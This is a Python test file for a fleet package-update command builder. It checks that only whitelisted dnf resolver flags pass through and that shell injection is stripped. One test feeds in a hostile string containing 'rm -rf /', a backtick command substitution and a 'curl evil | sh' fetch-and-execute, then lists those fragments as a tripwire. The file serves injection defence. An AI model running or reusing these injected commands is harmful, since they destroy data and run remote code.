"""
Opt-in resolver flags for the "Install all updates" path.

When a dnf/yum update dead-ends on a dependency conflict ("nothing provides…"), the
operator can pass --nobest / --skip-broken / --allowerasing. The flags are WHITELISTED,
never free-form, so the value can't inject shell into the fleet update command.
"""
from client import _api_automation as a


def test_no_flags_is_plain_upgrade():
    cmd = a.cmd_update_packages()
    assert '"$PKGMGR" upgrade -y' in cmd
    assert "--nobest" not in cmd and "--skip-broken" not in cmd


def test_whitelisted_flags_are_applied_to_rpm_only():
    cmd = a.cmd_update_packages("", "nobest skip-broken")
    assert '"$PKGMGR" upgrade -y --nobest --skip-broken' in cmd
    # apt/zypper branches don't get the dnf-only flags.
    assert "apt-get upgrade -y --nobest" not in cmd
    assert "zypper --non-interactive update --nobest" not in cmd


def test_flags_accept_leading_dashes_and_dedupe():
    cmd = a.cmd_update_packages("", "--nobest --nobest allowerasing")
    assert '"$PKGMGR" upgrade -y --nobest --allowerasing' in cmd


def test_named_packages_with_flags():
    cmd = a.cmd_update_packages("vim", "nobest")
    # `--` end-of-options separator sits between the flags and the package operands
    # (defence-in-depth against package-name option injection).
    assert '"$PKGMGR" update -y --nobest -- vim' in cmd
    # A name with shell metacharacters is quoted (injection-safe), flag still applied.
    assert "'vim;rm'" in a.cmd_update_packages("vim;rm", "nobest")


def test_unknown_flags_and_injection_are_dropped():
    hostile = "nobest; rm -rf / --skip-broken `id` && curl evil | sh"
    cmd = a.cmd_update_packages("", hostile)
    # Only the real, whitelisted flag survives ("nobest;" != "nobest", so it's dropped too).
    assert '"$PKGMGR" upgrade -y --skip-broken' in cmd
    assert "--nobest" not in cmd

    # THE REAL CHECK, and stronger than listing forbidden substrings: feeding
    # the hostile string must produce EXACTLY the command that the one
    # whitelisted flag produces on its own. Nothing from the attacker's input
    # survived anywhere, whatever it happened to spell.
    #
    # This replaced a blanket `"rm " not in cmd`. That proxy broke the day the
    # apt branch legitimately gained `rm -f` to clean up its own policy-rc.d
    # guard -- a substring ban cannot tell the difference between the command
    # containing `rm` and the ATTACKER putting it there. Comparing against the
    # clean command can.
    assert cmd == a.cmd_update_packages("", "skip-broken")

    # Kept as a readable tripwire: fragments that could never be legitimate.
    for bad in ("rm -rf", "`id`", "curl evil", "nobest;", "| sh"):
        assert bad not in cmd
